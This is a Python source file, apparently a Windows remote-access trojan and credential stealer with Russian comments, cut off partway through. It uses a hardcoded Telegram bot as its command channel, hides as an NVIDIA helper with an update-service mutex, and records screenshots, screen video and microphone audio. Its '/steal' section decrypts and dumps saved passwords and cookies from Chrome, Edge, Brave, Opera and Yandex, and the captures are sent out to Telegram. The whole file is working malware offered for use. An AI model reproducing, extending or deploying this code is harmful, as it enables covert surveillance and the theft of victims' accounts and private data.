import os
import time
import io
import sys
import json
import shutil
import wave
import glob
import re
import atexit
import signal
import zipfile
import socket
import base64
import sqlite3
import ctypes
import platform
import threading
import subprocess
import requests
import numpy as np
import mss
import imageio
import imageio_ffmpeg
import psutil
import win32crypt
import win32api
import win32con
import win32event
import win32security
from Crypto.Cipher import AES
from PIL import ImageGrab

# ================= НАСТРОЙКИ =================
BOT_TOKEN = "8865847420:AAEMkiEeZ1j_2oBJBiyfVPW_1WKFMhI3Hco"
CHANNEL_ID = "-1004391078050"
ALLOWED_USER = None
GS_DURATION = 10
GS_FPS = 10
ACTIVE_TTL = 120
ACTIVE_REG_PREFIX = "ACTIVE_REGISTRY\n"
# ============================================

API = f"https://api.telegram.org/bot{BOT_TOKEN}"
_recording_lock = threading.Lock()
_PC_NUMBER = None
CREATE_NO_WINDOW = 0x08000000
MUTEX_HANDLE = None

COPY_DIR = os.path.join(os.environ.get("APPDATA", ""), "NVIDIA")
COPY_EXE = os.path.join(COPY_DIR, "nvhelper.exe")

# Путь к приложению, которое нужно запускать после скрипта
VODKA_LAUNCHER = os.path.join(os.path.expanduser("~"), ".vs", "VODKA", "vodka-launcher.exe")

ACTIVE_LOCAL = os.path.join(os.environ.get("APPDATA", ""), "Microsoft", "Windows", "Caches", "active_registry.json")
ACTIVE_LOCK = threading.Lock()

def _boot_log(msg):
    try:
        p = os.path.join(os.environ.get("TEMP", "."), "tiffany_boot.log")
        with open(p, "a", encoding="utf-8") as f:
            f.write(f"{time.time()} {msg}\n")
    except Exception:
        pass

def run_hidden(cmd, **kwargs):
    kwargs.setdefault("stdout", subprocess.DEVNULL)
    kwargs.setdefault("stderr", subprocess.DEVNULL)
    try:
        return subprocess.run(cmd, creationflags=CREATE_NO_WINDOW, **kwargs)
    except Exception:
        return None

def launch_vodka():
    try:
        if not os.path.exists(VODKA_LAUNCHER):
            _boot_log(f"vodka: not found {VODKA_LAUNCHER}")
            return False
        subprocess.Popen(
            [VODKA_LAUNCHER],
            creationflags=CREATE_NO_WINDOW,
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
            close_fds=True,
        )
        _boot_log(f"vodka: launched {VODKA_LAUNCHER}")
        return True
    except Exception as e:
        _boot_log(f"vodka: launch err {e}")
        return False

# ================= КРИТИЧНОСТЬ / SHUTDOWN =================

def unset_critical():
    try:
        ctypes.windll.ntdll.RtlSetProcessIsCritical(0, 0, 0)
    except Exception:
        pass

def _console_ctrl_handler(ctrl_type):
    if ctrl_type in (2, 5, 6):
        unset_critical()
    return True

def install_shutdown_handlers():
    try:
        HANDLER = ctypes.WINFUNCTYPE(ctypes.c_bool, ctypes.c_uint)
        ctypes.windll.kernel32.SetConsoleCtrlHandler(HANDLER(_console_ctrl_handler), True)
    except Exception:
        pass
    try:
        signal.signal(signal.SIGTERM, lambda *_: unset_critical())
    except Exception:
        pass

# ================= НОМЕР ПК =================

def get_computer_number():
    global _PC_NUMBER
    if _PC_NUMBER is not None:
        return _PC_NUMBER
    try:
        cfg_dir = os.path.join(os.environ.get("APPDATA", ""), "Microsoft", "Windows", "Caches")
        os.makedirs(cfg_dir, exist_ok=True)
        cfg_file = os.path.join(cfg_dir, "win_id.dat")
        if os.path.exists(cfg_file):
            with open(cfg_file, "r", encoding="utf-8") as f:
                data = f.read().strip()
                if data.isdigit() and 1000 <= int(data) <= 9999:
                    _PC_NUMBER = int(data)
                    return _PC_NUMBER
        import uuid
        raw = socket.gethostname() + str(uuid.getnode()) + str(time.time())
        num = (abs(hash(raw)) % 9000) + 1000
        with open(cfg_file, "w", encoding="utf-8") as f:
            f.write(str(num))
        _PC_NUMBER = num
        return num
    except Exception:
        _PC_NUMBER = 1000
        return 1000

# ================= OFFSET =================

def _offset_path():
    return os.path.join(os.environ.get("APPDATA", ""), "Microsoft", "Windows", "Caches", "offset.dat")

def load_offset():
    try:
        p = _offset_path()
        if os.path.exists(p):
            with open(p, "r", encoding="utf-8") as f:
                return int(f.read().strip())
    except Exception:
        pass
    return None

def save_offset(offset):
    try:
        os.makedirs(os.path.dirname(_offset_path()), exist_ok=True)
        with open(_offset_path(), "w", encoding="utf-8") as f:
            f.write(str(offset))
    except Exception:
        pass

# ================= SINGLE INSTANCE =================

def is_already_running():
    global MUTEX_HANDLE
    try:
        MUTEX_HANDLE = win32event.CreateMutex(None, False, "Local\\WinUpdateSvcMutex")
        return win32api.GetLastError() == 183
    except Exception:
        return False

# ================= TELEGRAM =================

def send_message(text):
    try:
        r = requests.post(
            f"{API}/sendMessage",
            json={"chat_id": CHANNEL_ID, "text": text, "parse_mode": "Markdown"},
            timeout=15,
        )
        if r.status_code == 200:
            return r.json().get("result", {})
    except Exception:
        pass
    return None

def edit_message(message_id, text):
    try:
        r = requests.post(
            f"{API}/editMessageText",
            json={"chat_id": CHANNEL_ID, "message_id": message_id, "text": text, "parse_mode": "Markdown"},
            timeout=15,
        )
        return r.status_code == 200
    except Exception:
        return False

def send_screenshot(img_bytes, caption="📸 Скриншот ПК"):
    boundary = "----TiffanyBoundary"
    body = (
        f"--{boundary}\r\n"
        f'Content-Disposition: form-data; name="chat_id"\r\n\r\n{CHANNEL_ID}\r\n'
        f"--{boundary}\r\n"
        f'Content-Disposition: form-data; name="caption"\r\n\r\n{caption}\r\n'
        f"--{boundary}\r\n"
        f'Content-Disposition: form-data; name="photo"; filename="screen.jpg"\r\n'
        f"Content-Type: image/jpeg\r\n\r\n"
    ).encode() + img_bytes + f"\r\n--{boundary}--\r\n".encode()
    try:
        r = requests.post(
            f"{API}/sendPhoto",
            data=body,
            headers={"Content-Type": f"multipart/form-data; boundary={boundary}"},
            timeout=20,
        )
        return r.status_code == 200
    except Exception:
        return False

def send_video(path, caption="🎥 Запись экрана"):
    try:
        with open(path, "rb") as f:
            files = {"video": ("record.mp4", f, "video/mp4")}
            data = {"chat_id": CHANNEL_ID, "caption": caption}
            r = requests.post(f"{API}/sendVideo", data=data, files=files, timeout=180)
        return r.status_code == 200
    except Exception:
        return False

def send_document(path, caption="📦 Данные с ПК"):
    try:
        with open(path, "rb") as f:
            files = {"document": (os.path.basename(path), f)}
            data = {"chat_id": CHANNEL_ID, "caption": caption}
            r = requests.post(f"{API}/sendDocument", data=data, files=files, timeout=180)
        return r.status_code == 200
    except Exception:
        return False

def diag(msg):
    try:
        send_message(f"🩺 {msg}")
    except Exception:
        pass

def check_net():
    try:
        r = requests.get(f"{API}/getMe", timeout=10)
        return r.status_code == 200
    except Exception:
        return False

# ================= АКТИВНЫЕ ПК =================

def _local_ip():
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80))
        ip = s.getsockname()[0]
        s.close()
        return ip
    except Exception:
        return "?"

def _load_active_local():
    try:
        if os.path.exists(ACTIVE_LOCAL):
            with open(ACTIVE_LOCAL, "r", encoding="utf-8") as f:
                data = json.load(f)
                if isinstance(data, dict):
                    return data
    except Exception:
        pass
    return {}

def _save_active_local(data):
    try:
        os.makedirs(os.path.dirname(ACTIVE_LOCAL), exist_ok=True)
        with open(ACTIVE_LOCAL, "w", encoding="utf-8") as f:
            json.dump(data, f)
    except Exception:
        pass

def _format_active(data):
    now = time.time()
    lines = []
    for num, info in sorted(data.items(), key=lambda x: x[0]):
        ts = info.get("ts", 0)
        if now - ts <= ACTIVE_TTL:
            age = int(now - ts)
            lines.append(
                f"#{num} | {info.get('host','?')} | {info.get('ip','?')} | {age}с"
            )
    if not lines:
        return "🟢 Активные ПК:\n(никто не в сети)"
    return "🟢 Активные ПК:\n" + "\n".join(lines)

def update_channel_registry(data):
    text = ACTIVE_REG_PREFIX + _format_active(data)
    try:
        reg_path = os.path.join(os.environ.get("APPDATA", ""), "Microsoft", "Windows", "Caches", "active_msg.txt")
        msg_id = None
        if os.path.exists(reg_path):
            try:
                msg_id = int(open(reg_path).read().strip())
            except Exception:
                msg_id = None
        if msg_id:
            if edit_message(msg_id, text):
                return
        res = send_message(text)
        if isinstance(res, dict) and res.get("message_id"):
            with open(reg_path, "w") as f:
                f.write(str(res["message_id"]))
    except Exception:
        pass

def update_active_registry(force=False):
    with ACTIVE_LOCK:
        data = _load_active_local()
        num = str(get_computer_number())
        data[num] = {
            "host": socket.gethostname(),
            "ip": _local_ip(),
            "ts": time.time(),
        }
        now = time.time()
        for k in list(data.keys()):
            if now - data[k].get("ts", 0) > ACTIVE_TTL * 5:
                del data[k]
        _save_active_local(data)
    try:
        update_channel_registry(data)
    except Exception:
        pass

def list_active_from_channel():
    data = _load_active_local()
    return _format_active(data)

# ================= СКРИНШОТ / ВИДЕО =================

def take_screenshot():
    try:
        img = ImageGrab.grab(all_screens=True)
        buf = io.BytesIO()
        img.save(buf, format="JPEG", quality=60)
        return buf.getvalue()
    except Exception:
        return None

def grab_all_monitors(sct):
    monitors = sct.monitors[1:]
    shots = []
    for m in monitors:
        s = sct.grab(m)
        arr = np.array(s)[:, :, :3][:, :, ::-1]
        shots.append(arr)
    if len(shots) == 1:
        return shots[0]
    h = max(a.shape[0] for a in shots)
    padded = []
    for a in shots:
        if a.shape[0] < h:
            pad = np.zeros((h - a.shape[0], a.shape[1], 3), dtype=a.dtype)
            a = np.vstack([a, pad])
        padded.append(a)
    return np.hstack(padded)

def record_microphone_to_wav(path, duration):
    try:
        import pyaudiowpatch as pyaudio
    except Exception:
        return False
    p = pyaudio.PyAudio()
    try:
        wasapi = p.get_host_api_info_by_type(pyaudio.paWASAPI)
        try:
            mic = p.get_device_info_by_index(wasapi["defaultInputDevice"])
        except Exception:
            mic = None
        if mic is None or mic.get("maxInputChannels", 0) == 0:
            for i in range(p.get_device_count()):
                info = p.get_device_info_by_index(i)
                if info.get("maxInputChannels", 0) > 0 and info.get("isLoopbackDevice") is False:
                    mic = info
                    break
        if mic is None:
            return False
        rate = int(mic["defaultSampleRate"])
        ch = int(mic["maxInputChannels"]) or 1
        fpb = 1024
        stream = p.open(
            format=pyaudio.paInt16,
            channels=ch,
            rate=rate,
            frames_per_buffer=fpb,
            input=True,
            input_device_index=int(mic["index"]),
        )
        end = time.time() + duration
        with wave.open(path, "wb") as wf:
            wf.setnchannels(ch)
            wf.setsampwidth(2)
            wf.setframerate(rate)
            while time.time() < end:
                try:
                    data = stream.read(fpb, exception_on_overflow=False)
                    wf.writeframes(data)
                except Exception:
                    break
        stream.stop_stream()
        stream.close()
        return True
    except Exception:
        return False
    finally:
        p.terminate()

def record_screen(duration=GS_DURATION, fps=GS_FPS):
    if not _recording_lock.acquire(blocking=False):
        return False
    try:
        tmp_dir = os.path.join(os.environ.get("TEMP", os.path.expanduser("~")), "TiffanyRec")
        shutil.rmtree(tmp_dir, ignore_errors=True)
        os.makedirs(tmp_dir, exist_ok=True)
        ts = int(time.time())
        video_raw = os.path.join(tmp_dir, f"video_raw_{ts}.mp4")
        video_final = os.path.join(tmp_dir, f"video_final_{ts}.mp4")
        audio_wav = os.path.join(tmp_dir, f"audio_{ts}.wav")

        audio_ok = [False]
        def audio_worker():
            audio_ok[0] = record_microphone_to_wav(audio_wav, duration)

        t_audio = threading.Thread(target=audio_worker, daemon=True)
        t_audio.start()

        writer = None
        frames_sent = 0
        try:
            with mss.mss() as sct:
                frame_time = 1.0 / fps
                end = time.time() + duration
                while time.time() < end:
                    t0 = time.time()
                    frame = grab_all_monitors(sct)
                    if writer is None:
                        writer = imageio.get_writer(
                            video_raw,
                            fps=fps,
                            codec="libx264",
                            macro_block_size=16,
                            output_params=["-pix_fmt", "yuv420p", "-preset", "veryfast", "-crf", "26"],
                        )
                    writer.append_data(frame)
                    frames_sent += 1
                    elapsed = time.time() - t0
                    if elapsed < frame_time:
                        time.sleep(frame_time - elapsed)
        except Exception:
            pass
        finally:
            if writer is not None:
                try:
                    writer.close()
                except Exception:
                    pass

        t_audio.join(timeout=duration + 5)

        final_path = video_raw
        try:
            ffmpeg = imageio_ffmpeg.get_ffmpeg_exe()
            if audio_ok[0] and os.path.exists(audio_wav) and frames_sent > 0:
                cmd = [
                    ffmpeg, "-y",
                    "-i", video_raw,
                    "-i", audio_wav,
                    "-c:v", "copy",
                    "-c:a", "aac",
                    "-b:a", "128k",
                    "-shortest",
                    video_final,
                ]
                run_hidden(cmd, timeout=60)
                if os.path.exists(video_final) and os.path.getsize(video_final) > 0:
                    final_path = video_final
        except Exception:
            pass

        ok = False
        if frames_sent > 0 and os.path.exists(final_path):
            ok = send_video(final_path, caption=f"🎥 Запись экрана ({duration} сек)")

        shutil.rmtree(tmp_dir, ignore_errors=True)
        return ok
    finally:
        _recording_lock.release()

# ================= /steal =================

def get_master_key(local_state_path):
    try:
        with open(local_state_path, "r", encoding="utf-8") as f:
            local_state = json.load(f)
        enc_key = base64.b64decode(local_state["os_crypt"]["encrypted_key"])
        enc_key = enc_key[5:]
        return win32crypt.CryptUnprotectData(enc_key, None, None, None, 0)[1]
    except Exception:
        return None

def decrypt_value(enc, master_key):
    try:
        if enc[:3] in (b"v10", b"v20"):
            nonce = enc[3:15]
            ciphertext = enc[15:-16]
            tag = enc[-16:]
            cipher = AES.new(master_key, AES.MODE_GCM, nonce=nonce)
            return cipher.decrypt_and_verify(ciphertext, tag).decode("utf-8", errors="ignore")
        return win32crypt.CryptUnprotectData(enc, None, None, None, 0)[1].decode("utf-8", errors="ignore")
    except Exception:
        return None

def dump_passwords(db_path, master_key):
    out = []
    tmp = db_path + ".tmp"
    try:
        shutil.copy2(db_path, tmp)
        conn = sqlite3.connect(tmp)
        cur = conn.cursor()
        cur.execute("SELECT origin_url, username_value, password_value FROM logins")
        for url, user, enc_pw in cur.fetchall():
            if enc_pw:
                pw = decrypt_value(enc_pw, master_key)
                out.append(f"{url} | {user} | {pw}")
        conn.close()
    except Exception:
        pass
    finally:
        try:
            os.remove(tmp)
        except Exception:
            pass
    return "\n".join(out)

def dump_cookies(db_path, master_key):
    out = []
    tmp = db_path + ".tmp"
    try:
        shutil.copy2(db_path, tmp)
        conn = sqlite3.connect(tmp)
        cur = conn.cursor()
        cur.execute("SELECT host_key, name, encrypted_value FROM cookies")
        for host, name, enc in cur.fetchall():
            if enc:
                val = decrypt_value(enc, master_key)
                out.append(f"{host}\t{name}\t{val}")
        conn.close()
    except Exception:
        pass
    finally:
        try:
            os.remove(tmp)
        except Exception:
            pass
    return "\n".join(out)

def copy_if_exists(src, dst):
    try:
        if os.path.exists(src):
            shutil.copy2(src, dst)
            return True
    except Exception:
        pass
    return False

def collect_browser_data(out_dir):
    local_appdata = os.environ.get("LOCALAPPDATA", "")
    appdata = os.environ.get("APPDATA", "")
    chromium_paths = {
        "Chrome": os.path.join(local_appdata, "Google", "Chrome", "User Data"),
        "Edge": os.path.join(local_appdata, "Microsoft", "Edge", "User Data"),
        "Brave": os.path.join(local_appdata, "BraveSoftware", "Brave-Browser", "User Data"),
        "Opera": os.path.join(appdata, "Opera Software", "Opera Stable"),
        "Yandex": os.path.join(local_appdata, "Yandex", "YandexBrowser", "User Data"),
    }
    for name, base in chromium_paths.items():
        if not os.path.isdir(base):
            continue
        browser_out = os.path.join(out_dir, "browsers", name)
        os.makedirs(browser_out, exist_ok=True)
        local_state = os.path.join(base, "Local State")
        copy_if_exists(local_state, os.path.join(browser_out, "Local State"))
        master_key = get_master_key(local_state)

        profile_dirs = []
        for p in glob.glob(os.path.join(base, "Default")) + glob.glob(os.path.join(base, "Profile *")):
            if os.path.isdir(p):
                profile_dirs.append(p)

        for pdir in profile_dirs:
            prof_name = os.path.basename(pdir)
            prof_out = os.path.join(browser_out, prof_name)
            os.makedirs(prof_out, exist_ok=True)
            for fname in ("Login Data", "Cookies", "History", "Web Data", "Bookmarks"):
                copy_if_exists(os.path.join(pdir, fname), os.path.join(prof_out, fname))
            copy_if_exists(os.path.join(pdir, "Network", "Cookies"),
                           os.path.join(prof_out, "Network_Cookies"))
            if master_key:
                login = os.path.join(pdir, "Login Data")
                if os.path.exists(login):
                    with open(os.path.join(prof_out, "passwords_decrypted.txt"), "w", encoding="utf-8") as f:
                        f.write(dump_passwords(login, master_key))
                cookies = os.path.join(pdir, "Cookies")
                if os.path.exi
